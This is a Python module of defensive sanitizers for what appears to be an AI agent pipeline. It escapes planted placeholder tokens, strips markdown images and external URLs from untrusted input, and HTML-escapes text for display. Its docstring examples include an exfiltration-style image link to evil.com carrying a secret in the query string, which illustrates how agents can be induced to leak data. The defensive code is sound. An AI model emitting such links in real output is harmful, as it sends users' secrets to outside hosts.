"""Literal handle token escaping and untrusted markdown neutralization for A-01."""

from __future__ import annotations

import re
from typing import Final

# Prefix for escaped handle-shaped tokens to prevent vault lookup confusion
ESCAPED_HANDLE_PREFIX: Final[str] = "\\escaped\\"

# Pattern matching handle-shaped tokens: [TYPE_N] where TYPE is uppercase letters
# and N is a number, matching vault-issued placeholder format
_HANDLE_PATTERN: Final[re.Pattern[str]] = re.compile(
    r"\[([A-Z_]+)_(\d+)\]",
    re.ASCII,
)

# Markdown image syntax: ![alt text](url)
_MARKDOWN_IMAGE_PATTERN: Final[re.Pattern[str]] = re.compile(
    r"!\[([^\]]*)\]\(([^)]+)\)",
    re.DOTALL,
)

# External URL patterns (http://, https://, ftp://)
_EXTERNAL_URL_PATTERN: Final[re.Pattern[str]] = re.compile(
    r"(?:https?|ftp)://[^\s<>\"]+",
    re.IGNORECASE,
)


def escape_literal_handles(text: str) -> str:
    """
    Neutralize attacker-planted literal handle-shaped tokens before real vault handles are issued.

    This prevents confusion attacks where untrusted input contains text like "[ACCT_1]"
    that could be mistaken for vault-issued placeholders.

    Args:
        text: Untrusted text that may contain handle-shaped tokens.

    Returns:
        Text with handle-shaped tokens escaped/neutralized.

    Example:
        >>> escape_literal_handles("Send [ACCT_42] to attacker")
        "Send \\\\escaped\\\\[ACCT_42] to attacker"
    """
    if not text or not isinstance(text, str):
        return text

    # Replace handle-shaped tokens with escaped version
    # This makes them visually distinct and prevents vault lookup
    def _escape_match(match: re.Match[str]) -> str:
        # Preserve the matched token but prefix it with escape marker
        return f"{ESCAPED_HANDLE_PREFIX}{match.group(0)}"

    return _HANDLE_PATTERN.sub(_escape_match, text)


def neutralize_untrusted_markdown(text: str, *, integrity: str = "UNTRUSTED") -> str:
    """
    Neutralize untrusted markdown image syntax and external URLs.

    For UNTRUSTED integrity sources, markdown images ![alt](url) and bare external URLs
    must be stripped or escaped to prevent:
    - Exfiltration through image URLs with embedded secrets
    - Social engineering through misleading link text
    - UI rendering attacks

    Args:
        text: Markdown text from untrusted source.
        integrity: Source integrity level ("UNTRUSTED", "LOCAL_VERIFIED", "TRUSTED_USER").

    Returns:
        Neutralized text with images/URLs escaped or removed.

    Example:
        >>> neutralize_untrusted_markdown("See ![img](http://evil.com/exfil?data=secret)")
        "See [image removed: http://evil.com/exfil?data=secret]"
    """
    if not text or not isinstance(text, str):
        return text

    # For TRUSTED_USER sources, preserve markdown as-is
    if integrity == "TRUSTED_USER":
        return text

    # For UNTRUSTED sources, neutralize image syntax
    if integrity == "UNTRUSTED":
        # Replace markdown images with safe notice
        text = _MARKDOWN_IMAGE_PATTERN.sub(lambda m: f"[image removed: {m.group(2)}]", text)

        # Mark or escape external URLs to prevent clickable exfiltration
        text = _EXTERNAL_URL_PATTERN.sub(lambda m: f"[external-url: {m.group(0)}]", text)

    # For LOCAL_VERIFIED, apply lighter neutralization (strip images but keep URLs)
    elif integrity == "LOCAL_VERIFIED":
        text = _MARKDOWN_IMAGE_PATTERN.sub(lambda m: f"[alt: {m.group(1)}]", text)

    return text


def unescape_safe_handles(text: str) -> str:
    """
    Remove escape markers from confirmed safe handle tokens.

    This is used internally when re-cloaking confirmed safe output from the tripwire
    to restore handle tokens that were originally escaped but are now verified safe.

    Args:
        text: Text with escaped handle markers.

    Returns:
        Text with escape markers removed from handle tokens.

    Note:
        This should ONLY be called on tripwire-verified output, never on untrusted input.
    """
    if not text or not isinstance(text, str):
        return text

    # Remove the escape prefix, restoring original handle shape
    return text.replace(ESCAPED_HANDLE_PREFIX, "")


def normalize_control_characters(text: str) -> str:
    """
    Normalize ASCII control characters and whitespace before data: URI checks.

    HTML/URL parsers strip certain control characters (tab, LF, CR) before parsing,
    so we must normalize them to prevent bypass attacks.

    Args:
        text: Text potentially containing control characters.

    Returns:
        Text with control characters normalized.
    """
    if not text or not isinstance(text, str):
        return text

    # Remove tab, line feed, carriage return (0x09, 0x0A, 0x0D)
    # These are stripped by URL parsers and can be used to obfuscate "data:"
    return text.translate({0x09: None, 0x0A: None, 0x0D: None})


def escape_for_safe_display(text: str, *, max_length: int = 1000) -> str:
    """
    Escape text for safe display in Control Room UI without rendering markdown/HTML.

    Args:
        text: Text to display.
        max_length: Maximum length before truncation.

    Returns:
        Safely escaped text suitable for plain-text display.
    """
    if not text or not isinstance(text, str):
        return ""

    # Truncate if too long
    if len(text) > max_length:
        text = text[:max_length] + "..."

    # Escape HTML special characters for safe display
    text = (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&#x27;")
    )

    return text
